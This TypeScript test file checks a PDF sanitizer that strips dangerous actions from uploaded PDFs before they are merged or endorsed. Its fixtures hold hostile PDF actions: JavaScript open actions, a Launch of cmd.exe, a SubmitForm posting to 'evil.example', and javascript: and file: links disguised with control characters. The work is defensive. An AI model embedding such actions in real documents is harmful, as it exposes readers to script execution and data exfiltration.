/**
 * P4-4 (remediation 2026-09): copyPages carries page-level /AA
 * JavaScript actions and /Launch, /JavaScript, /SubmitForm, /ImportData
 * annotation actions from uploaded PDFs into the export. The merge
 * sanitizes every uploaded document before copying its pages: the
 * catalog /OpenAction and /AA go, every page /AA goes, and an
 * annotation whose action subtype is dangerous loses the action key
 * (the annotation itself stays). A plain https link survives.
 */
import { describe, it, expect } from 'vitest';
import { PDFDocument, PDFName, PDFDict, PDFArray, PDFHexString, PDFString, StandardFonts } from 'pdf-lib';
import { sanitizePdfActions } from '@/lib/pdf-sanitize';
import { composeSamePage } from '@/lib/same-page-endorsement';
import { mergeAttachmentsIntoPdf, type MergeItem } from '@/lib/enclosure-attachments';

/** A one-page PDF carrying every action the sanitizer must strip, plus one it must keep. */
async function hostilePdf(): Promise<Uint8Array> {
  const doc = await PDFDocument.create();
  const page = doc.addPage([612, 792]);
  const ctx = doc.context;

  const jsAction = ctx.obj({ Type: 'Action', S: 'JavaScript', JS: PDFString.of('app.alert(1)') });
  // Page-level additional-actions: /O (page open) runs JavaScript.
  page.node.set(PDFName.of('AA'), ctx.obj({ O: jsAction }));
  // Catalog-level open action and additional actions.
  doc.catalog.set(PDFName.of('OpenAction'), jsAction);
  doc.catalog.set(PDFName.of('AA'), ctx.obj({ WC: jsAction }));

  const rect = [72, 72, 200, 100];
  const launch = ctx.obj({
    Type: 'Annot', Subtype: 'Link', Rect: rect,
    A: ctx.obj({ Type: 'Action', S: 'Launch', F: PDFString.of('cmd.exe') }),
  });
  const submit = ctx.obj({
    Type: 'Annot', Subtype: 'Link', Rect: rect,
    A: ctx.obj({ Type: 'Action', S: 'SubmitForm', F: PDFString.of('https://evil.example/collect') }),
  });
  const jsUri = ctx.obj({
    Type: 'Annot', Subtype: 'Link', Rect: rect,
    A: ctx.obj({ Type: 'Action', S: 'URI', URI: PDFString.of('javascript:alert(1)') }),
  });
  const annotAA = ctx.obj({
    Type: 'Annot', Subtype: 'Widget', Rect: rect,
    AA: ctx.obj({ Fo: jsAction }),
  });
  const safeLink = ctx.obj({
    Type: 'Annot', Subtype: 'Link', Rect: rect,
    A: ctx.obj({ Type: 'Action', S: 'URI', URI: PDFString.of('https://www.marines.mil/') }),
  });
  page.node.set(
    PDFName.of('Annots'),
    ctx.obj([ctx.register(launch), ctx.register(submit), ctx.register(jsUri), ctx.register(annotAA), ctx.register(safeLink)]),
  );
  return doc.save();
}

interface Found {
  pageAA: boolean;
  catalogOpenAction: boolean;
  catalogAA: boolean;
  annotSubtypes: string[];
  annotAA: number;
  annotCount: number;
}

/** Walks the last page of a document and reports what actions remain. */
async function inspect(bytes: Uint8Array): Promise<Found> {
  const doc = await PDFDocument.load(bytes);
  const page = doc.getPages()[doc.getPageCount() - 1];
  const annotSubtypes: string[] = [];
  let annotAA = 0;
  let annotCount = 0;
  const annots = page.node.lookup(PDFName.of('Annots'));
  if (annots instanceof PDFArray) {
    for (let i = 0; i < annots.size(); i++) {
      const annot = annots.lookup(i);
      if (!(annot instanceof PDFDict)) continue;
      annotCount += 1;
      const a = annot.lookup(PDFName.of('A'));
      if (a instanceof PDFDict) {
        const s = a.lookup(PDFName.of('S'));
        annotSubtypes.push(s instanceof PDFName ? s.decodeText() : '?');
      }
      if (annot.lookup(PDFName.of('AA')) instanceof PDFDict) annotAA += 1;
    }
  }
  return {
    pageAA: page.node.has(PDFName.of('AA')),
    catalogOpenAction: doc.catalog.has(PDFName.of('OpenAction')),
    catalogAA: doc.catalog.has(PDFName.of('AA')),
    annotSubtypes,
    annotAA,
    annotCount,
  };
}

describe('P4-4 sanitizePdfActions', () => {
  it('the crafted fixture carries the actions before sanitizing (round trip proves the leak)', async () => {
    const found = await inspect(await hostilePdf());
    expect(found.pageAA).toBe(true);
    expect(found.catalogOpenAction).toBe(true);
    expect(found.annotSubtypes).toEqual(['Launch', 'SubmitForm', 'URI', 'URI']);
    expect(found.annotAA).toBe(1);
  });

  it('strips catalog OpenAction/AA, page AA and dangerous annotation actions; keeps the annotation and an https link', async () => {
    const doc = await PDFDocument.load(await hostilePdf());
    const removed = sanitizePdfActions(doc);
    expect(removed).toBeGreaterThan(0);
    const found = await inspect(await doc.save());
    expect(found.pageAA).toBe(false);
    expect(found.catalogOpenAction).toBe(false);
    expect(found.catalogAA).toBe(false);
    expect(found.annotCount).toBe(5);
    expect(found.annotAA).toBe(0);
    expect(found.annotSubtypes).toEqual(['URI']);
  });

  it('is a no-op on a clean document', async () => {
    const doc = await PDFDocument.create();
    doc.addPage();
    expect(sanitizePdfActions(doc)).toBe(0);
  });

  it('mergeAttachmentsIntoPdf does not carry the actions into the export', async () => {
    const base = await PDFDocument.create();
    base.addPage([612, 792]);
    const hostile = await hostilePdf();
    const items: MergeItem[] = [{
      number: 1,
      attachment: {
        id: 'h', fileName: 'hostile.pdf', title: 'Hostile', mimeType: 'application/pdf',
        bytes: hostile.buffer.slice(hostile.byteOffset, hostile.byteOffset + hostile.byteLength) as ArrayBuffer,
      },
    }];
    const merged = await mergeAttachmentsIntoPdf(await base.save(), items, { coverPages: false });
    const found = await inspect(merged);
    expect(found.pageAA).toBe(false);
    expect(found.catalogOpenAction).toBe(false);
    expect(found.annotSubtypes).toEqual(['URI']);
    expect(found.annotAA).toBe(0);
    expect(found.annotCount).toBe(5);
  });
});

describe('an uploaded letter under a same-page endorsement', () => {
  // The endorsement is drawn onto the uploaded file itself, so everything
  // in that file reaches the export unless it is stripped.
  async function letter(text: string, hostile: boolean): Promise<Uint8Array> {
    const doc = hostile ? await PDFDocument.load(await hostilePdf()) : await PDFDocument.create();
    const page = hostile ? doc.getPage(0) : doc.addPage([612, 792]);
    page.drawText(text, { x: 72, y: 700, size: 12, font: await doc.embedFont(StandardFonts.TimesRoman) });
    if (hostile) {
      doc.addJavaScript('onload', 'app.alert(1)');
      const ctx = doc.context;
      const js = () => ctx.obj({ S: 'JavaScript', JS: PDFString.of('app.alert(1)') });
      const field = ctx.register(ctx.obj({ T: PDFString.of('parent'), Kids: [], AA: ctx.obj({ K: js() }) }));
      doc.catalog.set(PDFName.of('AcroForm'), ctx.obj({ Fields: [field], XFA: PDFString.of('<xdp/>') }));
      const bookmark = ctx.register(ctx.obj({ Title: PDFString.of('Page 1'), A: js() }));
      doc.catalog.set(PDFName.of('Outlines'), ctx.obj({ First: bookmark, Last: bookmark, Count: 1 }));
    }
    return doc.save();
  }
  const documentScripts = async (bytes: Uint8Array) =>
    (await PDFDocument.load(bytes)).catalog.lookupMaybe(PDFName.of('Names'), PDFDict)?.has(PDFName.of('JavaScript')) ?? false;

  it('carries no scripts or actions when the block fits on the page', async () => {
    const host = await letter('Basic letter', true);
    expect(await documentScripts(host)).toBe(true);
    const result = await composeSamePage(host, await letter('Endorsement', false));
    if (!result.fits) throw new Error(result.reason);
    const found = await inspect(result.bytes);
    expect([found.pageAA, found.catalogOpenAction, found.catalogAA, found.annotAA]).toEqual([false, false, false, 0]);
    expect(found.annotSubtypes).toEqual(['URI']);
    expect(await documentScripts(result.bytes)).toBe(false);
    // The form field, the bookmark and the page text stay; their scripts go.
    const { catalog } = await PDFDocument.load(result.bytes);
    const form = catalog.lookup(PDFName.of('AcroForm'), PDFDict);
    const field = form.lookup(PDFName.of('Fields'), PDFArray).lookup(0, PDFDict);
    const bookmark = catalog.lookup(PDFName.of('Outlines'), PDFDict).lookup(PDFName.of('First'), PDFDict);
    expect(form.has(PDFName.of('XFA'))).toBe(false);
    expect([field.has(PDFName.of('T')), field.has(PDFName.of('AA'))]).toEqual([true, false]);
    expect([bookmark.has(PDFName.of('Title')), bookmark.has(PDFName.of('A'))]).toEqual([true, false]);
  });

  it('keeps a font that happens to be named AA', async () => {
    const doc = await PDFDocument.create();
    const font = await doc.embedFont(StandardFonts.TimesRoman);
    const fonts = doc.context.obj({ AA: font.ref, A: font.ref });
    doc.addPage().node.set(PDFName.of('Resources'), doc.context.obj({ Font: fonts }));
    await doc.flush();
    expect(sanitizePdfActions(doc)).toBe(0);
    expect([fonts.has(PDFName.of('AA')), fonts.has(PDFName.of('A'))]).toEqual([true, true]);
  });
});

describe('which actions survive', () => {
  const survives = async (action: Record<string, unknown>) => {
    const doc = await PDFDocument.create();
    doc.addPage();
    const ctx = doc.context;
    const bookmark = ctx.obj({ A: ctx.obj(action as Parameters<typeof ctx.obj>[0]) }) as PDFDict;
    ctx.register(bookmark);
    sanitizePdfActions(doc);
    return bookmark.has(PDFName.of('A'));
  };
  const link = (uri: string) => ({ S: 'URI', URI: PDFString.of(uri) });

  it('a page jump, a viewer command, and web or mail links', async () => {
    for (const action of [{ S: 'GoTo' }, { S: 'Named', N: 'NextPage' }, link('https://www.marines.mil/'), link('mailto:a@example.mil'), link('www.marines.mil')]) {
      expect(await survives(action), JSON.stringify(action.S)).toBe(true);
    }
  });

  it('nothing else, including a media action carrying a script and a disguised scheme', async () => {
    for (const action of [{ S: 'Rendition', JS: PDFString.of('app.alert(1)') }, { S: 'Movie' }, { S: 'SomethingNew' }, link('file:///C:/x.exe'), link('java\tscript:alert(1)')]) {
      expect(await survives(action), JSON.stringify(action.S)).toBe(false);
    }
  });

  it('no link a viewer could read as something other than a web, mail or phone address', async () => {
    const raw = (bytes: string) => ({ S: 'URI', URI: PDFHexString.of(Buffer.from(bytes, 'latin1').toString('hex')) });
    // 0x18 to 0x1F decode to accent marks in PDF text, so a check on the text misses them.
    for (const uri of ['\x18javascript:alert(1)', 'java\x1fscript:alert(1)', 'java\x7fscript:x', 'https://a.mil/\x01', '\\\\host\\share', '//host/share', '/C:/x.exe', '../x.exe', `https://a.mil/${'a'.repeat(9000)}`, '']) {
      expect(await survives(raw(uri)), JSON.stringify(uri)).toBe(false);
    }
    expect(await survives({ S: 'URI' })).toBe(false);
    for (const uri of ['http://a.mil', 'tel:+15555550100', 'www.marines.mil/a?b=c']) {
      expect(await survives(raw(uri)), uri).toBe(true);
    }
  });

  it('a file base address for links is dropped', async () => {
    const doc = await PDFDocument.create();
    doc.addPage();
    doc.catalog.set(PDFName.of('URI'), doc.context.obj({ Base: PDFString.of('file:///C:/') }));
    sanitizePdfActions(doc);
    expect(doc.catalog.has(PDFName.of('URI'))).toBe(false);
  });

  it('a file whose objects point at each other is cleaned, not looped over', async () => {
    const doc = await PDFDocument.create();
    doc.addPage();
    const ctx = doc.context;
    const js = () => ctx.obj({ S: 'JavaScript', JS: PDFString.of('app.alert(1)') });
    const [parent, kid] = [ctx.nextRef(), ctx.nextRef()];
    ctx.assign(parent, ctx.obj({ Kids: [kid], Self: parent, AA: { K: js() } }));
    ctx.assign(kid, ctx.obj({ Parent: parent, A: js() }));
    doc.catalog.set(PDFName.of('AcroForm'), ctx.obj({ Fields: [parent] }));
    const loaded = await PDFDocument.load(await doc.save());
    expect(sanitizePdfActions(loaded)).toBe(2);
  });
});
